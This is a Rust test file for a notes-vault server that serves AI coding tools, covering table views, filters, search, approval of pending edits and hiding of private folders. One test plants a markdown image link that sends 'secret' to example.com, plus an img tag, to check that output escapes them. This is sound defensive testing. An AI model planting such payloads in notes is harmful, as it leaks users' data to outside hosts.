//! `table`, the filters of `recall`, and bases as files, against the real server.

mod bench;

use bench::{ASK, Bench, TOKEN, version, waits};
use spacelink_memory::access::Level;
use spacelink_memory::{Memory, Place, TableAsked};

const INVOICES: &str = "\
filters: file.inFolder(\"Work/Invoices\")
views:
  - type: table
    name: Open
    filters: status == \"open\"
    order: [file.name, client, amount, due]
    sort: [{property: due, direction: ASC}]
    summaries: {amount: Sum}
  - type: table
    name: All
    groupBy: {property: client, direction: ASC}
    order: [file.name, amount]
";

fn invoice(status: &str, client: &str, amount: &str, due: &str) -> String {
    format!("---\nstatus: {status}\nclient: {client}\namount: {amount}\ndue: {due}\n---\n# Invoice\n")
}

fn vault() -> Bench {
    let bench = Bench::new();
    bench.put("Work/Invoices.base", INVOICES);
    bench.put("Work/Invoices/2026-014.md", &invoice("open", "Hartono", "1200", "2026-12-28"));
    bench.put("Work/Invoices/2026-017.md", &invoice("open", "Dewi", "450", "2026-12-30"));
    bench.put("Work/Invoices/2026-019.md", &invoice("open", "Bakti", "3100", "2027-01-04"));
    bench.put("Work/Invoices/2026-003.md", &invoice("paid", "Hartono", "80", "2026-02-01"));
    bench.put("Home/Tea.md", "# Tea\n\nGreen.\n");
    bench
}

fn table(memory: &Memory, base: &str, filter: &str) -> Result<String, String> {
    memory.table(&TableAsked { base, filter, ..TableAsked::default() }, None)
}

const OPEN: &str = "\
Work/Invoices.base, view \"Open\": 3 of 3 rows.

| file | client | amount | due |
| --- | --- | --- | --- |
| Work/Invoices/2026-014.md | Hartono | 1200 | 2026-12-28 |
| Work/Invoices/2026-017.md | Dewi | 450 | 2026-12-30 |
| Work/Invoices/2026-019.md | Bakti | 3100 | 2027-01-04 |

Sum of amount: 4750";

#[test]
fn a_base_comes_as_rows_from_the_app_closed_and_running() {
    for running in [false, true] {
        let bench = vault();
        let app = running.then(|| bench.app());
        let ai = bench.ai("claude-code");
        for name in ["Work/Invoices.base", "Invoices.base", "invoices", "Work/Invoices#open", "[[Invoices.base]]"] {
            assert_eq!(table(&ai, name, "").unwrap(), OPEN, "{name}");
        }
        assert_eq!(bench.runs(&["table", "Work/Invoices.base#Open"], "").unwrap(), OPEN);
        assert_eq!(
            table(&ai, "Invoices#All", "").unwrap(),
            "Work/Invoices.base, view \"All\": 4 of 4 rows.\n\
             \n## Bakti (1 row)\n\n| file | amount |\n| --- | --- |\n| Work/Invoices/2026-019.md | 3100 |\n\
             \n## Dewi (1 row)\n\n| file | amount |\n| --- | --- |\n| Work/Invoices/2026-017.md | 450 |\n\
             \n## Hartono (2 rows)\n\n| file | amount |\n| --- | --- |\n| Work/Invoices/2026-003.md | 80 |\n| Work/Invoices/2026-014.md | 1200 |"
        );
        if let Some(app) = app {
            app.quit();
        }
    }
}

#[test]
fn a_filter_a_sort_and_columns_need_no_base() {
    let bench = vault();
    let ai = bench.ai("claude-code");
    let asked = TableAsked {
        filter: "status == \"open\" && amount > 1000",
        columns: "client, amount * 2, file.name",
        sort: "amount desc",
        ..TableAsked::default()
    };
    let rows = "\
2 of 2 rows.

| file | client | amount * 2 |
| --- | --- | --- |
| Work/Invoices/2026-019.md | Bakti | 6200 |
| Work/Invoices/2026-014.md | Hartono | 2400 |";
    assert_eq!(ai.table(&asked, None).unwrap(), rows);
    let command =
        ["table", "--filter", asked.filter, "--columns", asked.columns, "--sort", asked.sort, "--max-tokens", "900"];
    assert_eq!(bench.runs(&command, "").unwrap(), rows);
    // With a base both have to hold, and its columns are the ones asked for.
    let asked = TableAsked { base: "Invoices", filter: "client != \"Dewi\"", columns: "due", ..TableAsked::default() };
    let told = ai.table(&asked, None).unwrap();
    assert!(told.starts_with("Work/Invoices.base, view \"Open\": 2 of 2 rows.\n\n| file | due |\n"), "{told}");
    assert_eq!(table(&ai, "", "status == \"lost\"").unwrap(), "No notes fit. 5 notes were looked at.");
}

#[test]
fn what_is_wrong_is_said() {
    let bench = vault();
    bench.put("Books.base", "views: [{type: table, name: A}]\n");
    bench.put("Broken.base", "views:\n  - type: table\n    name: A\n    name: B\n");
    let ai = bench.ai("claude-code");
    assert_eq!(table(&ai, "", " ").unwrap_err(), "Give a base, a filter, or both.");
    let told = table(&ai, "Work/Bills.base", "").unwrap_err();
    assert!(told.starts_with("There is no base \"Work/Bills.base\" you can read. Those you can: "), "{told}");
    for name in ["Books.base", "Work/Invoices.base", "Broken.base"] {
        assert!(told.contains(name), "{told}");
    }
    assert_eq!(
        table(&ai, "Invoices#Paid", "").unwrap_err(),
        "\"Invoices\" has no view \"Paid\". Its views: Open, All."
    );
    let told = table(&ai, "Broken", "").unwrap_err();
    assert!(told.starts_with("\"Broken.base\" cannot be read. Line 4: "), "{told}");
    for filter in ["status ==", "status = \"open\"", "SELECT status FROM \"Work\"", "isEmpty()"] {
        let told = table(&ai, "", filter).unwrap_err();
        assert!(told.starts_with("The filter cannot be read: "), "{filter}: {told}");
    }
    let told = ai.table(&TableAsked { base: "Invoices", offset: 9, ..TableAsked::default() }, None).unwrap_err();
    assert_eq!(told, "There are only 3 rows.");
    // No text in the vault asks for this, and it may not go on for ever.
    let long = "(\"a\".repeat(1000)).split(\"\").map(\"b\".repeat(1000).split(\"\").map(value.length)).length > 0";
    let told = table(&ai, "", long);
    assert_eq!(
        told.unwrap(),
        "5 files were left out because the filter failed for them.\nIn Home/Tea.md: This formula takes too long.\nNo notes fit. 5 notes were looked at."
    );
}

/// Rows are never cut, and going on from where the last answer ended gives each once.
#[test]
fn many_rows_come_in_parts() {
    let bench = Bench::new();
    for nth in 0..140 {
        bench.put(&format!("List/Note {nth:03}.md"), &format!("---\nnth: {nth}\ngroup: {}\n---\n", nth / 50));
    }
    bench.put("List.base", "views:\n  - type: table\n    name: All\n    filters: file.ext == \"md\"\n    groupBy: {property: group, direction: ASC}\n    order: [nth]\n    summaries: {nth: Sum}\n");
    let ai = bench.ai("codex");
    let (mut offset, mut seen, mut parts) = (0, Vec::new(), 0);
    loop {
        let asked = TableAsked { base: "List", offset, ..TableAsked::default() };
        let told = ai.table(&asked, Some(200)).unwrap();
        assert!(told.len() < 200 * 7 / 2 + 40, "{}", told.len());
        assert!(told.ends_with("Sum of nth: 9730"), "over all rows: {told}");
        seen.extend(told.lines().filter_map(|line| line.strip_prefix("| List/")).map(str::to_string));
        parts += 1;
        let head = told.lines().next().unwrap();
        match head.split_once("Call again with offset ") {
            Some((_, rest)) => offset = rest.split(' ').next().unwrap().parse().unwrap(),
            None => break,
        }
    }
    assert!(parts > 5, "{parts}");
    let mut once = seen.clone();
    once.dedup();
    assert_eq!((seen.len(), once.len()), (140, 140));
}

/// "None" is only true of a property that is there.
#[test]
fn a_filter_that_finds_nothing_says_why() {
    let bench = vault();
    bench.put("Private/Pay.md", "---\npay: 1\n---\n");
    bench.set(Level::Full, &["Private"]);
    let ai = bench.ai("claude-code");
    let none = "No notes fit. 5 notes were looked at.";
    let there = "There are: amount, client, due, status.";
    assert_eq!(table(&ai, "", "status == \"late\" && file.name != \"x\"").unwrap(), none);
    assert_eq!(
        table(&ai, "", "list(status).filter(value == 1).length > 0 && note.deadline < today()").unwrap(),
        format!("{none} No note has the property \"deadline\". {there}")
    );
    assert_eq!(
        table(&ai, "", "pay == 1").unwrap(),
        format!("{none} No note has the property \"pay\". {there}"),
        "as of one that is not there"
    );
    assert_eq!(ai.recall("[Status:late]", None, None).unwrap(), none);
    assert_eq!(
        ai.recall("[status=open]", None, None).unwrap(),
        format!("{none} No note has the property \"status=open\". {there}")
    );

    // What a formula cannot do is said of the first file it fails for.
    bench.put("Work/Invoices/2026-020.md", &invoice("open", "\"[[Hartono]]\"", "1", "2026-12-28"));
    let told = table(&ai, "", "client.contains(\"Hart\") && status == \"open\"").unwrap();
    assert!(
        told.starts_with(
            "1 file was left out because the filter failed for it.\n\
             In Work/Invoices/2026-020.md: \"contains\" does not work on a link."
        ),
        "{told}"
    );
    assert!(told.contains("1 of 1 row."), "{told}");
}

/// `src/core/bases/source.test.ts` and `src/core/graph` have the rules.
#[test]
fn links_lead_where_the_app_says() {
    let bench = Bench::new();
    bench.put("Ann.md", "");
    bench.put("Work/Ann.md", "");
    bench.put("Home/Ben.md", "---\naliases: [Benny]\n---\n");
    bench.put("Home/pic.png", "x");
    // The `\` in a table stands before its `|` and belongs to no name.
    bench.put("Work/Table.md", "| a | b |\n| --- | --- |\n| [[Home/Ben\\|B]] | ![[pic.png\\|100]] [[Nobody\\|N]] |\n");
    // A path that leads nowhere leaves the name at its end, and `Ann.md` is a path too. One
    // that leaves the vault leaves nothing.
    bench.put(
        "Work/Up.md",
        "[a](../Home/Ben.md) [b](../Other/Ann.md) [[../Ann]] [[Old/Ann]] [[Old/Benny]] [[../../Ann]]\n",
    );
    let ai = bench.ai("codex");
    let asked = |filter: &'static str, columns: &'static str| {
        let told = ai.table(&TableAsked { filter, columns, ..TableAsked::default() }, None).unwrap();
        told.lines().filter(|line| line.starts_with("| Work/")).collect::<Vec<_>>().join("\n")
    };
    assert_eq!(
        asked("file.links.length > 0", "file.links, file.embeds"),
        "| Work/Table.md | Home/Ben.md, Nobody | Home/pic.png |\n| Work/Up.md | Ann.md, Work/Ann.md, Home/Ben.md, ../../Ann |  |"
    );
    assert_eq!(asked("file.hasLink(\"pic.png\")", ""), "| Work/Table.md |");
    // A file that is no note has properties too: none.
    let told = table(&ai, "", "file.ext == \"png\" && file.properties != null").unwrap();
    assert!(told.starts_with("1 of 1 row."), "{told}");
}

/// An AI pastes what it is given into notes, and a picture there is fetched on opening.
#[test]
fn nothing_a_note_says_leaves_its_cell() {
    let bench = Bench::new();
    let bad = "![x](https://example.com/?q=secret) a|b \\\\| <img src=x>";
    bench.put("A.md", &format!("---\nsay: '{bad}'\nlines: \"one\\n| two | three |\\n## Four\"\n---\n"));
    let base = format!(
        "properties: {{note.say: {{displayName: '{bad}'}}}}\nviews:\n  - {{type: table, name: 'V ![y](https://example.com)', groupBy: {{property: say, direction: ASC}}, order: [say, lines]}}\nfilters: file.ext == \"md\"\n"
    );
    bench.put("B.base", &base);
    let told = table(&bench.ai("codex"), "B", "").unwrap();
    assert!(!told.contains("![") && !told.contains("<img"), "{told}");
    assert_eq!(told.lines().count(), 7, "{told}");
    assert!(told.contains(r"a\|b \\\\\| &lt;img") || told.contains(r"a\|b"), "{told}");
}

/// Asked with the hidden folder there and without it, every answer is the same.
#[test]
fn a_hidden_folder_is_as_if_it_were_not_there() {
    let answers = |with_it: bool, by_rule: bool, reached: &str| {
        let bench = vault();
        bench.put("Home/Links.md", "---\nto: \"[[Salary]]\"\nstatus: open\n---\n[[Salary]] ![[Chart.canvas]]\n");
        bench.put("Bookmarks.md", "- [Open](spacelink:search?q=%5Bstatus%3Aopen%5D)\n");
        if with_it {
            bench.put("Private/Salary.md", &invoice("open", "Secret", "9000", "2026-12-25"));
            bench.put("Private/Secret.base", INVOICES);
            bench.put("Private/Chart.canvas", "{\"nodes\":[],\"edges\":[]}");
            bench.put("Private/Links.md", "[[Tea]]\n");
        }
        if by_rule {
            bench.rules(&["=write", "Private=none"]);
        } else {
            bench.set(Level::Full, &["Private"]);
        }
        // The times of the files are not what is asked about.
        let time = std::time::SystemTime::UNIX_EPOCH + std::time::Duration::from_secs(1_790_000_000);
        for path in [
            "Work/Invoices.base",
            "Home/Links.md",
            "Bookmarks.md",
            "Home/Tea.md",
            "Work/Invoices/2026-014.md",
            "Work/Invoices/2026-017.md",
            "Work/Invoices/2026-019.md",
            "Work/Invoices/2026-003.md",
        ] {
            std::fs::File::options().write(true).open(bench.at(path)).unwrap().set_modified(time).unwrap();
        }
        let app = (reached != "closed").then(|| bench.app());
        if let Some(app) = app.as_ref().filter(|_| reached == "server") {
            let address = format!("http://{}", app.at());
            bench.settings.lock().unwrap().place = Place::Elsewhere { address, token: TOKEN.into() };
        }
        let ai = bench.ai("claude-code");
        let mut told: Vec<Result<String, String>> = Vec::new();
        for command in [
            &["table", "--filter", "status == \"open\"", "--columns", "amount"][..],
            &["table", "Private/Secret.base"],
            &["read", "Private/Chart.canvas"],
            &["canvas", "Private/Chart.canvas", r#"[{"do":"add","text":"x"}]"#],
            &["recall", "[status:open]"],
            &["tasks", "--show", "comments"],
        ] {
            told.push(bench.runs(command, ""));
        }
        for (base, filter) in [
            ("Private/Secret.base", ""),
            ("Secret", ""),
            ("Private/Secret.base#Open", ""),
            ("Invoices", ""),
            ("", "status == \"open\""),
            ("", "file.hasLink(\"Salary\")"),
            ("", "file.inFolder(\"Private\")"),
            ("", "file.backlinks.length > 0"),
            ("", "file(\"Private/Salary.md\").properties.amount > 0"),
        ] {
            told.push(table(&ai, base, filter));
        }
        let columns = "file.links, file.embeds, file(\"Salary\"), file(\"Private/Salary\"), file.links[0].asFile()";
        told.push(ai.table(&TableAsked { filter: "file.name == \"Links\"", columns, ..TableAsked::default() }, None));
        for query in
            ["[client:Secret]", "[amount:>5000]", "[status:open]", "path:Private", "saved:Secret", "saved:Open"]
        {
            told.push(ai.recall(query, None, None));
        }
        for path in ["Private/Chart.canvas", "Chart", "Private/Secret.base", "Private/Salary.md"] {
            told.push(ai.read_note(path, 0, None));
            told.push(ai.edit_note(path, "a", "b", false));
            told.push(ai.write_note(path, INVOICES, None));
            let changes = serde_json::json!([{ "do": "add", "id": "a", "text": "x" }]);
            // The id of a card is another one each time.
            told.push(ai.edit_canvas(path, &changes, None).map(|told| told.split(" (").next().unwrap().to_string()));
        }
        told.push(ai.overview(None));
        told.push(ai.tasks("comments", None, None));
        told
    };
    for (by_rule, reached) in [(false, "closed"), (true, "closed"), (false, "app"), (true, "app"), (true, "server")] {
        let (without, with) = (answers(false, by_rule, reached), answers(true, by_rule, reached));
        // `Chart` and the like make new files of ours in both.
        for (without, with) in without.iter().zip(&with) {
            assert_eq!(without, with);
            let told = with.as_ref().unwrap_or_else(|why| why);
            assert!(!told.contains("9000") && !told.contains("Those you can: Private"), "{told}");
        }
    }
}

#[test]
fn rows_are_without_what_waits() {
    let bench = vault();
    bench.rules(ASK);
    let ai = bench.ai("claude-code");
    assert_eq!(
        ai.edit_note("2026-014", "status: open", "status: paid", false).unwrap(),
        waits("Work/Invoices/2026-014.md")
    );
    let one = "(1 change you suggested to these notes is waiting for approval. The rows are without it.)";
    assert_eq!(table(&ai, "Invoices", "").unwrap(), format!("{OPEN}\n\n{one}"));
    assert!(!table(&ai, "Invoices", "client == \"Dewi\"").unwrap().contains("waiting"), "not of these rows");
    assert_eq!(ai.edit_note("Invoices.base", "name: All", "name: Every", false).unwrap(), waits("Work/Invoices.base"));
    let told = table(&ai, "Invoices", "").unwrap();
    assert!(
        told.ends_with("(2 changes you suggested to these notes are waiting for approval. The rows are without them.)"),
        "{told}"
    );
    assert_eq!(ai.write_note("Work/New.base", "views: []\n", None).unwrap(), waits("Work/New.base"));
    let there =
        "There is no file \"Work/New.base\" you can read. You suggested it, and it waits for the user's approval.";
    assert_eq!(table(&ai, "Work/New", "").unwrap_err(), there);
    assert_eq!(ai.read_note("Work/New.base", 0, None).unwrap_err(), there);
}

#[test]
fn a_base_is_written_and_edited_as_a_note_is_and_stays_one() {
    let bench = vault();
    let ai = bench.ai("claude-code");
    let refused = ai.write_note("Home/Tea.base", "views:\n  - type: table\n   name: x\n", None).unwrap_err();
    assert!(refused.starts_with("This is not a base SpaceLink can read. Line 3: "), "{refused}");
    assert!(refused.ends_with(". Nothing was saved."), "{refused}");
    assert!(!bench.at("Home/Tea.base").exists());
    let made = ai.write_note("Home/Tea.base", "views:\n  - {type: table, name: All}\n", None).unwrap();
    assert!(made.starts_with("Created Home/Tea.base (version "), "{made}");
    assert!(!bench.at("Home/Tea.base.md").exists());
    let told = ai.write_note("home/tea.base", "views: []\n", None).unwrap_err();
    assert!(told.starts_with("Home/Tea.base exists already."), "{told}");
    // Written by this AI, and so known to it.
    let replaced = ai.write_note("Home/Tea.base", "views: []\n", Some(&version(&made))).unwrap();
    assert!(replaced.starts_with("Replaced Home/Tea.base"), "{replaced}");
    // A name without an ending means the note first.
    let told = ai.read_note("Tea", 0, None).unwrap();
    assert!(told.starts_with("Home/Tea.md ("), "{told}");
    let read = ai.read_note("Invoices", 0, None).unwrap();
    assert!(
        read.starts_with("Work/Invoices.base (version ") && read.ends_with(&format!("\n---\n{INVOICES}")),
        "{read}"
    );
    let told = ai.edit_note("Invoices", "name: All", "name: [All", false).unwrap_err();
    assert!(told.starts_with("This is not a base SpaceLink can read. Line "), "{told}");
    assert_eq!(bench.get("Work/Invoices.base"), INVOICES);
    let told = ai.edit_note("Invoices", "name: All", "name: Every", false).unwrap();
    assert!(told.starts_with("Changed 1 place in Work/Invoices.base (version "), "{told}");
    // One that is broken already may be repaired.
    bench.put("Broken.base", "views:\n  - type: table\n    name: A\n    name: B\n");
    assert!(ai.edit_note("Broken.base", "    name: B\n", "", false).unwrap().starts_with("Changed 1 place"));
    // All else is a note as before.
    assert!(ai.write_note("Page.html", "x", None).unwrap().starts_with("Created Page.html.md"));
}

/// By the rules of the app these are words. An AI that means a filter gets a wrong
/// list, and has to be told.
#[test]
fn what_looks_like_a_filter_and_is_none_is_said() {
    let bench = Bench::new();
    bench.put("A.md", "---\nstatus: open\ntags: [x]\n---\nTea\n");
    bench.put("B.md", "---\nstatus: done\n---\nTea at 10:30\n");
    let ai = bench.ai("claude-code");
    let brackets = "(status:open was taken as words. For the property write [status:open].)";
    for query in ["status:open", "tea -status:open", "tag:x status:open"] {
        let told = ai.recall(query, None, None).unwrap();
        assert!(told.starts_with(brackets), "{query}: {told}");
    }
    let told = ai.recall("tea -tag:x", None, None).unwrap();
    assert!(told.starts_with("(-tag:x leaves out notes that say so in their text."), "{told}");
    assert!(told.contains("!file.hasTag"), "{told}");
    // Not every word with a colon is one.
    for query in ["10:30", "tea", "owner:ann", "[status:open]", "\"status:open\"", "tag:x"] {
        let told = ai.recall(query, None, None).unwrap();
        assert!(!told.contains("was taken as") && !told.contains("leaves out"), "{query}: {told}");
    }
}

#[test]
fn recall_takes_and_leaves_out_notes_by_their_properties() {
    let bench = vault();
    let ai = bench.ai("claude-code");
    let told = ai.recall("[status:open] [due:<2027-01-01]", None, None).unwrap();
    assert!(told.contains("- Work/Invoices/2026-014.md ("), "{told}");
    assert!(told.contains(") status: open, due: 2026-12-28\n"), "{told}");
    assert!(told.ends_with("\n\n2 notes fit. table gives them as rows with other properties."), "{told}");
    let told = ai.recall("[status:open] -[client:dewi] -[client:Bakti]", Some("Work"), None).unwrap();
    assert!(told.ends_with("\n1 note fits. table gives them as rows with other properties."), "{told}");
    // The words are looked for among those that fit.
    let told = ai.recall("invoice [status:paid]", None, None).unwrap();
    assert!(told.contains("2026-003") && !told.contains("2026-014"), "{told}");
    let told = ai.recall("green [status:open]", None, None).unwrap();
    assert_eq!(told.lines().next().unwrap(), "Nothing about \"green\" in the notes that fit. Other words may find it.");
    assert_eq!(ai.recall("tag:none", None, None).unwrap(), "No notes fit. 5 notes were looked at.");
    assert!(ai.recall("[[Tea]]", None, None).unwrap().contains("## Home/Tea.md"), "no filter");
    let told = ai.recall("/gr[ea]+n/", None, None).unwrap();
    assert!(told.starts_with("(A pattern is searched for by its words here.)\n\n"), "{told}");
    let told = ai.recall("\"green tea\"", None, None).unwrap();
    assert!(told.starts_with("(Words in quotes are searched for one by one here.)\n\n## Home/Tea.md"), "{told}");
    let told = ai.recall("meaning:\"green\"", None, None).unwrap();
    assert!(told.starts_with("Search by meaning is off, so this went by words.\n\n## Home/Tea.md"), "{told}");
    let empty = "Say what to look for in `query`, in a few words.";
    for query in ["", " ", "tag:", "-"] {
        assert_eq!(ai.recall(query, None, None).unwrap_err(), empty, "{query}");
    }
    let few = ai.recall("[status]", None, Some(200)).unwrap();
    assert!(few.len() < 200 * 7 / 2 + 40, "{few}");
}

#[test]
fn a_search_the_user_saved_is_run_by_its_name() {
    let bench = vault();
    let ai = bench.ai("claude-code");
    let gone = "There is no saved search \"Open tasks\" in Bookmarks.md.";
    assert_eq!(ai.recall("saved:Open tasks", None, None).unwrap_err(), gone);
    bench.put(
        "Bookmarks.md",
        "- [Car](spacelink:search?q=car)\n- Work\n  - [Not paid \\[yet\\]](spacelink:search?q=%5Bstatus%3Aopen%5D%20path%3AWork)\n- [Loop](spacelink:search?q=saved%3ALoop)\n- [Site](https://example.com)\n",
    );
    assert_eq!(
        ai.recall("saved:Open tasks", None, None).unwrap_err(),
        format!("{gone} There is: Car, Not paid [yet], Loop.")
    );
    let told = ai.recall("saved:not paid [yet]", None, None).unwrap();
    assert!(told.starts_with("Search \"Not paid [yet]\": [status:open] path:Work\n\n- Work/"), "{told}");
    assert!(told.contains("\n3 notes fit."), "{told}");
    let told = ai.recall("saved:\"Not paid [yet]\" [client:Dewi]", None, None).unwrap();
    assert!(told.contains("\n1 note fits."), "{told}");
    let told = ai.recall("saved:Loop", None, None).unwrap();
    assert!(told.starts_with("Search \"Loop\": saved:Loop\n\n"), "one does not lead to the next: {told}");
    // Bookmarks nobody may read say nothing of what is in them.
    bench.rules(&["=write", "Bookmarks.md=none"]);
    assert_eq!(ai.recall("saved:Open tasks", None, None).unwrap_err(), gone);
    assert_eq!(ai.recall("saved:Car", None, None).unwrap_err(), gone.replace("Open tasks", "Car"));
}
